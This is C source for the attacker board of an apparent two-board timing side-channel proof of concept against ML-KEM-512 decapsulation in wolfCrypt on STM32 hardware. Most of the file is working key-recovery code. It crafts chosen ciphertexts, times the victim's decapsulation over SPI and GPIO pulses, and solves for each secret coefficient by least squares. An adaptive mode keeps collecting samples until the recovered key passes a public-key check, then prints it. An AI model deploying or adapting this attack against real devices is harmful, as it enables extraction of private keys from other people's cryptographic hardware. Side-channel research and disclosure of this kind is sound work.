  static uint32_t aw[NREPS_C_MAX], ah[NREPS_C_MAX], al[NREPS_C_MAX];
  if (nreps > NREPS_C_MAX) nreps = NREPS_C_MAX;
  int n = 0;
  for (int r = 0; r < nreps; r++) {
    __HAL_TIM_CLEAR_FLAG(&htim2, TIM_FLAG_CC1);
    uint32_t cstart = 0, rise = 0, fall = 0;
    if (use_bb) spi_send_decap_timed(ct, &cstart); else spi_send_decap_timed_hal(ct, &cstart);
    int ok = wait_edges(&rise, &fall);
    for (volatile int w2 = 0; w2 < 2000; w2++) { __NOP(); }
    spi_read(g_resp, 5);
    if (ok) { aw[n] = fall - rise; ah[n] = rise - cstart; al[n] = fall - cstart; n++; }
  }
  *w = stat_of(aw, n); *h = stat_of(ah, n); *l = stat_of(al, n);
}

/* Mode j: directly characterize the mode-I measurement on two fixed messages (m0 = all-zero, m1 = e_i0),
 * with both command-end references. No recovery, no LS -- just: does cstart depend on the ciphertext (bias),
 * and how big is the per-rep jitter? The key line is the handoff (rise-cstart) difference m1-m0: it should be
 * ~0 (the handoff is pre-decap, ciphertext-independent); a nonzero value means that cstart is ct-dependent. */
static void run_mode_i_jitter(int nreps)
{
  static uint8_t ct[CTSZ];
  const int i0 = 2;   /* fixed message bit for m1 (mode A's usual pick; the exact value is not critical here) */
  stat_t w0b, h0b, l0b, w0h, h0h, l0h, w1b, h1b, l1b, w1h, h1h, l1h;
  if (nreps > NREPS_C_MAX) nreps = NREPS_C_MAX;

  printf("-- mode j: mode-I channel self-test (fixed cts, no recovery), N=%d, i0=%d --\r\n", nreps, i0);
  printf("   width=fall-rise (victim-only), handoff=rise-cstart, latency=fall-cstart ; ticks @160MHz\r\n");

  craft_u(ct, 0, 0, 0, 1, 2);                 /* m0: all-zero decrypted message */
  jitter_run(ct, nreps, 1, &w0b, &h0b, &l0b);
  jitter_run(ct, nreps, 0, &w0h, &h0h, &l0h);
  craft_u(ct, 0, 0, 0, i0, 5);                /* m1: e_i0 */
  jitter_run(ct, nreps, 1, &w1b, &h1b, &l1b);
  jitter_run(ct, nreps, 0, &w1h, &h1h, &l1h);

  printf("  m0 (all-zero message):\r\n");
  print_stat("width",           &w0b);
  print_stat("handoff(bitbang)",&h0b);
  print_stat("handoff(HAL)",    &h0h);
  print_stat("latency(bitbang)",&l0b);
  print_stat("latency(HAL)",    &l0h);
  printf("  m1 (e_i0 message):\r\n");
  print_stat("width",           &w1b);
  print_stat("handoff(bitbang)",&h1b);
  print_stat("handoff(HAL)",    &h1h);
  print_stat("latency(bitbang)",&l1b);
  print_stat("latency(HAL)",    &l1h);

  printf("  DIAGNOSIS (m1-m0 of the means):\r\n");
  print_ticks("    width gap        = ", w1b.mean - w0b.mean, "  <- the real leak (mode C sees this)\r\n");
  print_ticks("    latency gap (BB) = ", l1b.mean - l0b.mean, "");
  print_ticks("   latency gap (HAL) = ", l1h.mean - l0h.mean, "  <- mode I; should match width gap\r\n");
  print_ticks("    cstart ct-bias (BB)  handoff m1-m0 = ", h1b.mean - h0b.mean, "");
  print_ticks("   (HAL) = ", h1h.mean - h0h.mean, "  <- want ~0; nonzero = ct-dependent cstart (bias)\r\n");
}

/* Black-box key recovery from a timing oracle `meas` (mode C pulse-width or mode I command->IRQ latency).
 * Reuses mode A's message bit (fixed_i0 > 0), or searches for one via the oracle if fixed_i0 <= 0 (fully
 * black-box). `tag` labels the output ("C"/"I"). Stops between coefficients if a VCP key is pressed.
 * Returns #correct. */
static int recover_bb(int fixed_i0, double (*meas)(const uint8_t *, int, double *), const char *tag,
                      int nreps, int nreps_anchor)
{
  static uint8_t ct[CTSZ];

  /* Anchors: m0 = all-zero message, m1 = e_i0; each averaged over nreps_anchor reps. The m0 pass also
   * returns the per-rep jitter (sd) so the grid reps can be auto-sized from it and the gap. */
  double sd = -1.0;
  craft_u(ct, 0, 0, 0, 1, 2);
  double T0 = meas(ct, nreps_anchor, &sd);
  int i0 = -1; double T1 = 0.0;
  if (fixed_i0 > 0) {
    i0 = fixed_i0;
    craft_u(ct, 0, 0, 0, i0, 5);
    T1 = meas(ct, nreps_anchor, NULL);
  } else {                                               /* fully black-box: pick the best-separated bit */
    double best = 0.0;
    for (int i = 1; i < 64; i++) {
      craft_u(ct, 0, 0, 0, i, 5);
      double t = meas(ct, nreps_anchor, NULL);
      double sep = (t > T0) ? (t - T0) : (T0 - t);
      if (sep > best) { best = sep; i0 = i; T1 = t; }
    }
  }
  if (i0 < 0 || T0 < 0.0 || T1 < 0.0) { printf("  [%s] anchor capture failed -- check wiring/trigger\r\n", tag); return -1; }

  double gap = T1 - T0;
  printf("  [%s] i0=%d anchors", tag, i0);
  print_ticks(" T0=", T0, "");
  print_ticks(" T1=", T1, "");
  print_ticks(" (gap ", gap, " ticks)\r\n");
  if (gap > -2.0 && gap < 2.0)
    printf("  [%s] WARNING: anchor gap < 2 ticks -- raise the anchor reps or check capture/clock\r\n", tag);

  /* Auto grid reps (nreps<=0): size so the per-coefficient mean-noise sd/sqrt(n) is a safe fraction of the
   * gap -- n = (AUTO_NREPS_K * sd / gap)^2 (K ~ 2x the sigma-margin to the gap/2 decision boundary). A clean
   * channel (mode C: tiny sd) lands at the floor; a jittery one (mode I) scales up, and a bigger found gap
   * needs fewer reps. */
  if (nreps <= 0) {
    double ag = (gap < 0.0) ? -gap : gap;
    int an = NREPS_C_MAX;
    if (ag > 0.5 && sd >= 0.0) {
      double need = (double)AUTO_NREPS_K * sd / ag;
      need = need * need;
      an = (need >= (double)NREPS_C_MAX) ? NREPS_C_MAX : (int)(need + 0.999);
    }
    if (an < 2) an = 2;
    nreps = an;
    printf("  [%s] auto NREPS=%d ", tag, nreps);
    print_ticks("(jitter sd=", sd, "");
    printf(" ticks, K=%d)\r\n", AUTO_NREPS_K);
  }
  printf("  [%s] press any key to stop (finishes the current coefficient first)\r\n", tag);

  int done = 0, correct = 0, stopped = 0;
  for (int p = 0; p < 2 && !stopped; p++) for (int j = 0; j < 256 && !stopped; j++) {
    int idx = p * 256 + j;
    if (idx < g_coef_start || idx >= g_coef_start + g_coef_count) continue;
    if (uart_rx_ready()) { stopped = 1; break; }         /* cooperative stop: do not start a new coefficient */
    int t = (((i0 - j) % 256) + 256) % 256;
    int sign = (j <= i0) ? 1 : -1;

    /* measure the 12 grid ciphertexts once; remember each hypothesis' predicted message bit */
    double rel[NE * ND];
    int    predbit[NE * ND][7];
    int k = 0;
    for (int ei = 0; ei < NE; ei++) for (int di = 0; di < ND; di++) {
      int d = DVALS[di], e = ELEVELS[ei];
      craft_u(ct, p, t, d, i0, e);
      double m = meas(ct, nreps, NULL);
      rel[k] = (m < 0.0) ? 1e30 : (m - T0);              /* relative to T0; 1e30 = failed capture, skip */
      for (int s = -3; s <= 3; s++)
        predbit[k][s + 3] = msgbit(dec4(e) - sign * dec10(d) * s);
      k++;
    }

    /* least squares: choose s minimizing sum (rel - (bit?gap:0))^2 over valid measurements */
    int ro = -3; double besterr = 0.0; int first = 1;
    for (int s = -3; s <= 3; s++) {
      double err = 0.0;
      for (int q = 0; q < NE * ND; q++) {
        if (rel[q] > 1e29) continue;                     /* skip failed capture */
        double ex = predbit[q][s + 3] ? gap : 0.0;
        double dd = rel[q] - ex;
        err += dd * dd;
      }
      if (first || err < besterr) { besterr = err; ro = s; first = 0; }
    }
    if (ro == kat_s[idx]) correct++;
    done++;
    if ((done % 16) == 0) printf("  [%s] progress %d/%d (idx %d): %d ok, %d bad\r\n",
                                 tag, done, g_coef_count, idx, correct, done - correct);
  }
  printf("  [%s] processed %d/%d coefficients: %d correct, %d incorrect%s\r\n",
         tag, done, g_coef_count, correct, done - correct, stopped ? " (stopped by user)" : "");
  return correct;
}

/* ======================================================================= */
/* Mode k: adaptive recovery, stop when wolfCrypt's public-key check passes  */
/* ======================================================================= */
/* Verify a recovered normal-domain secret (rec = s[0]||s[1]) against the victim's PUBLIC key with
 * wolfCrypt's poc_mlkem512_check_s (e = t - A*rec; valid iff every |e| <= eta1 = 3). Ground-truth-free:
 * a real attacker has the public key, not the answer key. Returns 1 iff rec is the real secret. */
static int kem_key_valid(const signed char *rec)
{
  static sword16 s16[512];
  for (int i = 0; i < 512; i++) s16[i] = (sword16)rec[i];
  return poc_mlkem512_check_s(s16, kat_pk);
}

/* Closed-loop recovery (the realistic framing: no answer key, just the public key). Measure the anchors and
 * i0 once, then ACCUMULATE grid measurements over rounds -- each round adds `step` reps/ciphertext, so the
 * cumulative decaps equal the count it stops at (no wasted queries). After each round recompute the whole
 * key by least-squares and test it with the public-key check; stop at the FIRST pass, which is deterministic
 * (a wrong key passes with prob ~ (7/3329)^512 ~ 0), hence provably correct and the exact minimum reps. The
 * per-round KAT count is only a demo cross-check (PASS should coincide with 512/512). Returns reps used. */
static int recover_adaptive(double (*meas)(const uint8_t *, int, double *), const char *tag,
                            int nreps_anchor)
{
  static uint8_t ct[CTSZ];
  static double  gridsum[512][NE * ND];        /* accumulated per-(coefficient, grid-ciphertext) sum */
  static signed char rec[512];

  /* anchors (m0, m1 = e_i0) + i0 self-search, once */
  double sd = -1.0;
  craft_u(ct, 0, 0, 0, 1, 2);
  double T0 = meas(ct, nreps_anchor, &sd);
  int i0 = -1; double T1 = 0.0, best = 0.0;
  for (int i = 1; i < 64; i++) {
    craft_u(ct, 0, 0, 0, i, 5);
    double t = meas(ct, nreps_anchor, NULL);
    double sep = (t > T0) ? (t - T0) : (T0 - t);
    if (sep > best) { best = sep; i0 = i; T1 = t; }
  }
  if (i0 < 0 || T0 < 0.0 || T1 < 0.0) { printf("  [%s] anchor capture failed -- check wiring/trigger\r\n", tag); return -1; }
  double gap = T1 - T0;
  printf("  [%s] i0=%d anchors", tag, i0);
  print_ticks(" T0=", T0, ""); print_ticks(" T1=", T1, ""); print_ticks(" (gap ", gap, " ticks)\r\n");
  printf("  [%s] escalating reps until the public-key check passes (press any key to stop)\r\n", tag);

  memset(gridsum, 0, sizeof gridsum);
  int step = (g_adapt_step > 0) ? g_adapt_step : 1;
  int total = 0, round = 0, stopped = 0;

  while (total < ADAPT_CAP && !stopped) {
    int b = step; if (total + b > ADAPT_CAP) b = ADAPT_CAP - total;
    for (int p = 0; p < 2 && !stopped; p++) for (int j = 0; j < 256 && !stopped; j++) {
      if (uart_rx_ready()) { stopped = 1; break; }
      int idx = p * 256 + j;
      int t = (((i0 - j) % 256) + 256) % 256;
      int sign = (j <= i0) ? 1 : -1;
      double rel[NE * ND]; int predbit[NE * ND][7]; int k = 0;
      for (int ei = 0; ei < NE; ei++) for (int di = 0; di < ND; di++) {
        int d = DVALS[di], e = ELEVELS[ei];
        craft_u(ct, p, t, d, i0, e);
        double m = meas(ct, b, NULL);
        if (m >= 0.0) gridsum[idx][k] += m * (double)b;    /* accumulate the sum of this round's b samples */
        rel[k] = gridsum[idx][k] / (double)(total + b) - T0;
        for (int s = -3; s <= 3; s++) predbit[k][s + 3] = msgbit(dec4(e) - sign * dec10(d) * s);
        k++;
      }
      int ro = -3; double besterr = 0.0; int first = 1;
      for (int s = -3; s <= 3; s++) {
        double err = 0.0;
        for (int q = 0; q < NE * ND; q++) { double ex = predbit[q][s + 3] ? gap : 0.0; double dd = rel[q] - ex; err += dd * dd; }
        if (first || err < besterr) { besterr = err; ro = s; first = 0; }
      }
      rec[idx] = (signed char)ro;
    }
    if (stopped) break;                      /* partial round -- do not test an inconsistent key */
    total += b;
    round++;
    int katok = 0; for (int i = 0; i < 512; i++) if (rec[i] == kat_s[i]) katok++;
    int valid = kem_key_valid(rec);
    printf("  [%s] round %d: reps=%d  KAT %d/512  pk-check %s\r\n",
           tag, round, total, katok, valid ? "PASS" : "FAIL");
    if (valid) {
      printf("  [%s] key VERIFIED against the public key at %d reps/ciphertext (%d decaps)\r\n",
             tag, total, total * 512 * NE * ND);
      printf("  recovered s = s[0]||s[1]:");
      for (int i = 0; i < 512; i++) { if (i % 32 == 0) printf("\r\n    "); printf("%d ", rec[i]); }
      printf("\r\n");
      return total;
    }
  }
  printf("  [%s] stopped at reps=%d without a valid key%s\r\n",
         tag, total, stopped ? " (user)" : " (cap reached)");
  return -1;
}

/* ======================================================================= */
/* Entry point                                                              */
/* ======================================================================= */
/* ======================================================================= */
/* Mode T: channel self-test (resolve a 1-cycle pulse difference, no decap)  */
/* ======================================================================= */
/* Measure the victim's pulse width (k extra CPU cycles) over `nreps` pulses; return mean ticks and
 * (via sd_out) the sample stddev. `cmd` selects CMD_PULSE (short) or CMD_PULSE_LONG (decap length).
 * No decap, no key -- pure measurement-channel test. */
static double measure_pulse_mean(uint8_t cmd, uint8_t k, int nreps, double *sd_out)
{
  static uint32_t buf[NREPS_C_MAX];
  if (nreps > NREPS_C_MAX) nreps = NREPS_C_MAX;
  int n = 0;
  for (int r = 0; r < nreps; r++) {
    __HAL_TIM_CLEAR_FLAG(&htim2, TIM_FLAG_CC1);
    spi_send(cmd, &k, 1);
    int ok = 0;
    uint32_t d = wait_trigger(&ok);
    for (volatile int w = 0; w < 2000; w++) { __NOP(); }
    spi_read(g_resp, 1);                               /* drain the victim's 1-byte ACK */
    if (ok) buf[n++] = d;
  }
  if (n == 0) { if (sd_out) *sd_out = -1.0; return -1.0; }
  uint64_t sum = 0;
  for (int i = 0; i < n; i++) sum += buf[i];
  double mean = (double)sum / (double)n;
  double var = 0.0;
  for (int i = 0; i < n; i++) { double e = (double)buf[i] - mean; var += e * e; }
  var /= (n > 1) ? (double)(n - 1) : 1.0;
  if (sd_out) *sd_out = sqrt(var);
  return mean;
}

/* Sweep the pulse width 0..TEST_KMAX cycles, report mean/step/resolution, and check that a 1-cycle
 * difference (k=0 vs k=1) is cleanly separated under the attack's NREPS averaging. No decap at all. */
static void run_channel_test(void)
{
  double m[TEST_KMAX + 1], sd[TEST_KMAX + 1];
  printf("  [T] A) SHORT pulse sweep vs injected cycles (no decap), %d reps/point\r\n", g_test_nreps);
  for (int k = 0; k <= TEST_KMAX; k++) {
    m[k] = measure_pulse_mean(CMD_PULSE, (uint8_t)k, g_test_nreps, &sd[k]);
    if (m[k] < 0.0) { printf("  [T] k=%d: no pulse captured -- check PF12 wiring/trigger\r\n", k); return; }
    printf("  [T] k=%d cyc:", k);
    print_ticks(" mean=", m[k], "");
    print_ticks(" sd=", sd[k], "");
    if (k > 0) print_ticks(" step=", m[k] - m[k - 1], "");
    printf(" ticks\r\n");
  }
  double slope = (m[TEST_KMAX] - m[0]) / (double)TEST_KMAX;
  print_ticks("  [T] resolution ~", slope, " attacker-ticks per victim cycle\r\n");

  /* 1-cycle separability under the attack's averaging: compare the MEANS (SEM = sd/sqrt(N)). */
  double dmean = m[1] - m[0];
  double sem0 = sd[0] / sqrt((double)g_test_nreps);
  double sem1 = sd[1] / sqrt((double)g_test_nreps);
  double comb = sqrt(sem0 * sem0 + sem1 * sem1) + 1e-9;
  double sep = dmean / comb;
  print_ticks("  [T] short 1-cycle (k0 vs k1): dmean=", dmean, "");
  print_ticks(" per-sample sd~", (sd[0] + sd[1]) / 2.0, "");
  print_ticks(" separation=", sep, " SEM\r\n");
  int pass_s = (dmean > 0.5 * slope) && (sep > 6.0);
  printf("  [T] short-pulse 1-cycle: %s\r\n",
         pass_s ? "RELIABLY DISTINGUISHED (PASS)" : "NOT reliable (FAIL)");

  /* B) Decap-length pulse, BLOCK measurement (all k0 then all k1): exposes clock-ratio DRIFT, which
   * scales with pulse length and defeats absolute long-pulse timing. */
  printf("  [T] B) LONG pulse (~decap length), block, %d reps/point\r\n", g_test_nreps_long);
  double sl0 = 0, sl1 = 0;
  double L0 = measure_pulse_mean(CMD_PULSE_LONG, 0, g_test_nreps_long, &sl0);
  double L1 = measure_pulse_mean(CMD_PULSE_LONG, 1, g_test_nreps_long, &sl1);
  if (L0 < 0.0 || L1 < 0.0) { printf("  [T] long pulse: no capture -- check wiring\r\n"); return; }
  print_ticks("  [T] block long: dmean=", L1 - L0, "");
  print_ticks(" per-sample sd~", (sl0 + sl1) / 2.0, "");
  print_ticks(" ticks (pulse ~", L0, " ticks) =>");
  print_ticks(" ", (sl0 + sl1) / 2.0 / L0 * 1e6, " ppm clock-ratio noise (incl. drift)\r\n");

  /* C) Same pulse, DRIFT-CANCELLED: measure k1 sandwiched between two k0 anchors, d = k1 - (a0+a1)/2,
   * so linear clock drift cancels. If C passes while B fails, the enemy is drift (fixable in mode C by
   * interleaved re-anchoring); if C also fails, residual white noise scales with length (need a shared
   * clock or a shorter trigger window). */
  printf("  [T] C) LONG pulse, drift-cancelled sandwich (k0,k1,k0), %d samples\r\n", g_test_nreps_long);
  double ds = 0, ds2 = 0; int np = 0;
  for (int r = 0; r < g_test_nreps_long; r++) {
    double a0 = measure_pulse_mean(CMD_PULSE_LONG, 0, 1, NULL);
    double t1 = measure_pulse_mean(CMD_PULSE_LONG, 1, 1, NULL);
    double a1 = measure_pulse_mean(CMD_PULSE_LONG, 0, 1, NULL);
    if (a0 < 0.0 || t1 < 0.0 || a1 < 0.0) continue;
    double d = t1 - 0.5 * (a0 + a1);
    ds += d; ds2 += d * d; np++;
  }
  if (np <= 0) { printf("  [T] sandwich: no capture\r\n"); return; }
  double dm = ds / (double)np;
  double dv = ds2 / (double)np - dm * dm; if (dv < 0.0) dv = 0.0;
  double dsd = sqrt(dv);
  double dsep = dm / (dsd / sqrt((double)np) + 1e-9);
  print_ticks("  [T] sandwich 1-cycle: dmean=", dm, "");
  print_ticks(" residual sd=", dsd, "");
  print_ticks(" (", dsd / L0 * 1e6, " ppm)");
  print_ticks(" separation=", dsep, " SEM\r\n");
  int pass_c = (dm > 0.5 * slope) && (dsep > 6.0);
  printf("  [T] long-pulse 1-cycle, drift-cancelled: %s\r\n",
         pass_c ? "RELIABLY DISTINGUISHED (PASS) -- mode C can resolve the 1-cycle leak on a full decap"
                : "still FAIL -- residual noise scales with length (shared clock / shorter window needed)");
}

/* PING the victim (expects an immediate ACK, no decap). */
static void do_ping(void)
{
  if (spi_send(CMD_PING, NULL, 0) == 0 && spi_read(g_resp, 1) == 0 && g_resp[0] == RESP_ACK)
    printf("victim PING: ACK ok\r\n");
  else
    printf("victim PING: no/!ACK (0x%02X) -- check wiring/clock/victim firmware\r\n", g_resp[0]);
}

static void print_menu(void)
{
  printf("\r\n==== menu (type a letter) ====\r\n");
  printf("  a : mode A only  -- exact DWT oracle (reference, ~5 min @24MHz)\r\n");
  printf("  c : mode C only  -- black-box PF12-pulse oracle, finds i0 itself (~12 min @24MHz)\r\n");
  printf("  i : mode I only  -- IRQ model: command-end -> data-ready edge (needs NREPS_I>>NREPS_C averaging)\r\n");
  printf("  b : both         -- mode A then mode C, C reuses A's i0 (~16 min @24MHz)\r\n");
  printf("  k : auto-recover -- escalate reps until wolfCrypt's public-key check passes (no answer key)\r\n");
  printf("  t : channel self-test -- resolve 1 cycle on short + decap-length pulses (no decap, ~30 s)\r\n");
  printf("  j : mode-I jitter test -- fixed cts, compare bit-bang vs HAL command-end (no recovery, ~1 min)\r\n");
  printf("  s : setup        -- tune reps / coefficient range at runtime (no rebuild)\r\n");
  printf("  p : ping victim\r\n");
  printf("select> ");
}

/* Read one keypress from the VCP (blocking), echo it, and return the lowercased letter. */
static int menu_getchar(void)
{
  uint8_t c = 0;
  uart_rx(&c, 1);
  printf("%c\r\n", (c >= 32 && c < 127) ? (char)c : '?');
  if (c >= 'A' && c <= 'Z') c += 32;
  return c;
}

/* Read a decimal number from the VCP (digits echoed). Enter with no digits returns -1 (keep current). */
static long menu_read_uint(void)
{
  long v = 0; int any = 0;
  for (;;) {
    uint8_t c = 0; uart_rx(&c, 1);
    if (c == '\r' || c == '\n') { printf("\r\n"); return any ? v : -1; }
    if (c >= '0' && c <= '9') { v = v * 10 + (c - '0'); if (v > 100000000L) v = 100000000L; any = 1; printf("%c", (char)c); }
  }
}

/* Setup sub-menu: tune the runtime knobs that don't need a rebuild / victim change / hardware change. */
static void run_setup(void)
{
  for (;;) {
    printf("\r\n-- setup (runtime knobs; no rebuild) --\r\n");
    printf("  1) NREPS_C         = %d   (mode C reps per ciphertext; 0 = auto from gap/jitter)\r\n", g_nreps_c);
    printf("  2) NREPS_C_ANCHOR  = %d   (mode C reps per anchor)\r\n", g_nreps_c_anchor);
    printf("  3) NREPS_I         = %d   (mode I reps per ciphertext; 0 = auto from gap/jitter)\r\n", g_nreps_i);
    printf("  4) NREPS_I_ANCHOR  = %d   (mode I reps per anchor)\r\n", g_nreps_i_anchor);
    printf("  5) COEF_START      = %d   (first coefficient, 0..511)\r\n", g_coef_start);
    printf("  6) COEF_COUNT      = %d   (how many coefficients, 1..512)\r\n", g_coef_count);
    printf("  7) TEST_NREPS      = %d   (mode T short-pulse reps)\r\n", g_test_nreps);
    printf("  8) TEST_NREPS_LONG = %d   (mode T long-pulse samples)\r\n", g_test_nreps_long);
    printf("  9) ADAPT_STEP      = %d   (mode k reps added per round; 1 = exact minimum)\r\n", g_adapt_step);
    printf("  q) back to main menu\r\n");
    printf("set knob> ");
    int sel = menu_getchar();
    int *tgt = NULL; const char *name = NULL; int lo = 1, hi = NREPS_C_MAX;
    switch (sel) {
    case '1': tgt = &g_nreps_c;         name = "NREPS_C";         lo = 0; break;  /* 0 = auto */
    case '2': tgt = &g_nreps_c_anchor;  name = "NREPS_C_ANCHOR";  break;
    case '3': tgt = &g_nreps_i;         name = "NREPS_I";         lo = 0; break;  /* 0 = auto */
    case '4': tgt = &g_nreps_i_anchor;  name = "NREPS_I_ANCHOR";  break;
    case '5': tgt = &g_coef_start;      name = "COEF_START";      lo = 0; hi = 511; break;
    case '6': tgt = &g_coef_count;      name = "COEF_COUNT";      lo = 1; hi = 512; break;
    case '7': tgt = &g_test_nreps;      name = "TEST_NREPS";      break;
    case '8': tgt = &g_test_nreps_long; name = "TEST_NREPS_LONG"; break;
    case '9': tgt = &g_adapt_step;      name = "ADAPT_STEP";      break;
    case 'q': case '\r': case '\n': return;
    default:  printf("unknown\r\n"); continue;
    }
    printf("new %s (%d..%d, Enter=keep): ", name, lo, hi);
    long v = menu_read_uint();
    if (v < 0)               { printf("(kept %d)\r\n", *tgt); continue; }
    if (v < lo || v > hi)    { printf("out of range [%d..%d], kept %d\r\n", lo, hi, *tgt); continue; }
    *tgt = (int)v;
    printf("%s = %d\r\n", name, *tgt);
  }
}

void attacker_run(void)
{
  BSP_LED_On(LED_GREEN);
  spi3_master_init();
  tim2_ic_init();
  nss_high();

  printf("\r\n==== two-board ML-KEM timing attack: ATTACKER (U5A5, SPI master) ====\r\n");
  fw_print_build_id("ATTACKER-U5A5");
#if ATTACKER_MCO_OUT
  printf("clock: SHARED-CLOCK build -- emitting 8 MHz on MCO1/PA8 to drive the victim (coherent timebase)\r\n");
#endif
  do_ping();

  for (;;) {
    print_menu();
    int choice = menu_getchar();
    int i0A = -1, cA, cC;
    switch (choice) {
    case 'a':
      printf("\n-- mode A (victim-reported cycle count): exact oracle --\r\n");
      recover(0, -1, &i0A);
      break;
    case 'c':
      printf("\n-- mode C (black-box, TIM2 capture of PF12 pulse): real remote side channel --\r\n");
      recover_bb(-1, measure_C_mean, "C", g_nreps_c, g_nreps_c_anchor);  /* black-box: find i0 via the oracle */
      break;
    case 'i':
      printf("\n-- mode I (IRQ model): time command-end -> victim data-ready edge --\r\n");
      recover_bb(-1, measure_I_mean, "I", g_nreps_i, g_nreps_i_anchor);  /* trigger as a one-edge data-ready IRQ */
      break;
    case 'b':
      printf("\n-- mode A (victim-reported cycle count): exact oracle --\r\n");
      cA = recover(0, -1, &i0A);
      printf("\n-- mode C (black-box, TIM2 capture of PF12 pulse): real remote side channel --\r\n");
      cC = recover_bb(i0A, measure_C_mean, "C", g_nreps_c, g_nreps_c_anchor);  /* reuse mode A's message bit */
      printf("\r\n==== RESULT: mode A %d/512, mode C %d/512 ====\r\n", cA, cC);
      break;
    case 't':
      printf("\n-- mode T (channel self-test): resolve a 1-cycle pulse, no decap --\r\n");
      run_channel_test();
      break;
    case 'j':
      printf("\n-- mode j (mode-I channel self-test): jitter & ct-bias of command-end -> done --\r\n");
      run_mode_i_jitter(g_test_nreps);
      break;
    case 'k':
      printf("\n-- mode k (adaptive): escalate reps until the recovered key passes the wolfCrypt pk-check --\r\n");
      recover_adaptive(measure_I_mean, "K", g_nreps_i_anchor);
      break;
    case 's':
      run_setup();
      break;
    case 'p':
      do_ping();
      break;
    case '\r': case '\n':
      break;                                      /* ignore line endings, reprint the menu */
    default:
      printf("unknown choice\r\n");
      break;
    }
    BSP_LED_Toggle(LED_BLUE);
  }
}
